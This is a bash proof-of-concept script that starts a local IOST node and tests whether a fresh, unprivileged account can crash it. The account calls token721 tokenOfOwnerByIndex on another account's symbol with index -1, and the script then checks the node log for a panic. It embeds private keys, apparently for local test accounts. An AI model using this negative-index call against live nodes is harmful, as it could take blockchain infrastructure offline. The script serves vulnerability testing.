#!/usr/bin/env bash
# F5 prerequisite check: a fresh account that never created a symbol calls the action
# on a symbol created by someone else, plus a control at index 0.
set -u
export LD_LIBRARY_PATH="$PWD/vm/v8vm/v8/libv8/_linux_amd64"
ADMIN_KEY="K1AqHEnk8Y4PEeY2UzyQJEUUgFhDK21tUGsoG49Mrqgx8n69iMWR91UdDYeAr6tWotNEtdSeNiiqguJwZNVP4sB"
PROD_KEY="1rANSfcRzr4HkhbUFZ7L1Zp69JZZHiDDq5v7dNSbbEqeU4jxy3fszV4HGiaLQEyqVpS1dKT9g7zCVRxBVzuiUzB"
IW=(./bin/iwallet -s 127.0.0.1:30002 --chain_id 1020 --account_dir /tmp/iw --expiration 90)
rm -rf /tmp/iw; mkdir -p /tmp/iw
sep() { echo; echo "===== $* ====="; }
rss() { awk '/VmRSS/{print $2}' /proc/"$(cat /tmp/node.pid)"/status 2>/dev/null; }
alive() { kill -0 "$(cat /tmp/node.pid)" 2>/dev/null && echo alive || echo dead; }
call1() { timeout 120 "${IW[@]}" call "$1" "$2" "$3" --account "$4" 2>&1 | grep -aE "statusCode|message" | head -3; }

cat > /tmp/t721e.yml <<YML
acc:
  id: producer000
  seckey: "$PROD_KEY"
  algorithm: ed25519
genesis: config/genesis
vm:
  jspath: vm/v8vm/v8/libjs/
  loglevel: ""
db:
  ldbpath: storageT5
p2p:
  listenaddr: 127.0.0.1:30000
  seednodes: []
  chainid: 1020
  version: 1
  datapath: p2pT5
  inboundConn: 20
  outboundConn: 10
  adminPort: 30005
rpc:
  enable: true
  gatewayaddr: 127.0.0.1:30001
  grpcaddr: 127.0.0.1:30002
  trytx: false
  exectx: false
  allowOrigins:
    - "*"
debug:
  listenaddr: 127.0.0.1:30003
log:
  filelog:
    path: logsT5
    level: info
    enable: true
  consolelog:
    level: info
    enable: true
YML
rm -rf storageT5 p2pT5 logsT5; mkdir -p storageT5 p2pT5 logsT5
(./bin/iserver -f /tmp/t721e.yml > nodeT5.log 2>&1 & echo $! > /tmp/node.pid)
for _ in $(seq 1 60); do curl -s -m 2 -X POST 127.0.0.1:30001/getChainInfo -d '{}' | grep -q head_block && break; sleep 2; done
sleep 6
"${IW[@]}" account import admin "$ADMIN_KEY" 2>&1 | tail -1
"${IW[@]}" account import producer000 "$PROD_KEY" 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 100 --account admin 2>&1 | tail -1
"${IW[@]}" sys ram-buy 100000 --account admin 2>&1 | tail -1
"${IW[@]}" call token.iost transfer '["iost","admin","producer000","100",""]' --account admin 2>&1 | tail -1
"${IW[@]}" sys gas-pledge 10 --account producer000 2>&1 | tail -1
"${IW[@]}" sys ram-buy 20000 --account producer000 2>&1 | tail -1

sep "A) producer000 creates a token721 symbol (the target of the call, not attacker's own)"
call1 token721.iost create '["negidx5","producer000",5]' producer000
sep "node $(alive)"

sep "B) fresh account vanilla000 (never created a symbol) is funded"
timeout 120 "${IW[@]}" account create vanilla000 --account admin --initial_balance 100 --initial_gas_pledge 60 --initial_ram 20000 2>&1 | tail -3
sep "node $(alive)"

sep "C) control: vanilla000 calls tokenOfOwnerByIndex on producer000 symbol, index 0"
call1 token721.iost tokenOfOwnerByIndex '["negidx5","producer000",0]' vanilla000
sep "node $(alive)"

sep "D) vanilla000 calls index -1 on the same symbol"
call1 token721.iost tokenOfOwnerByIndex '["negidx5","producer000",-1]' vanilla000
sleep 3
sep "node $(alive) final rss=$(rss) kB"
sep "panic"
grep -aiE "panic|index out of range" nodeT5.log | head -6
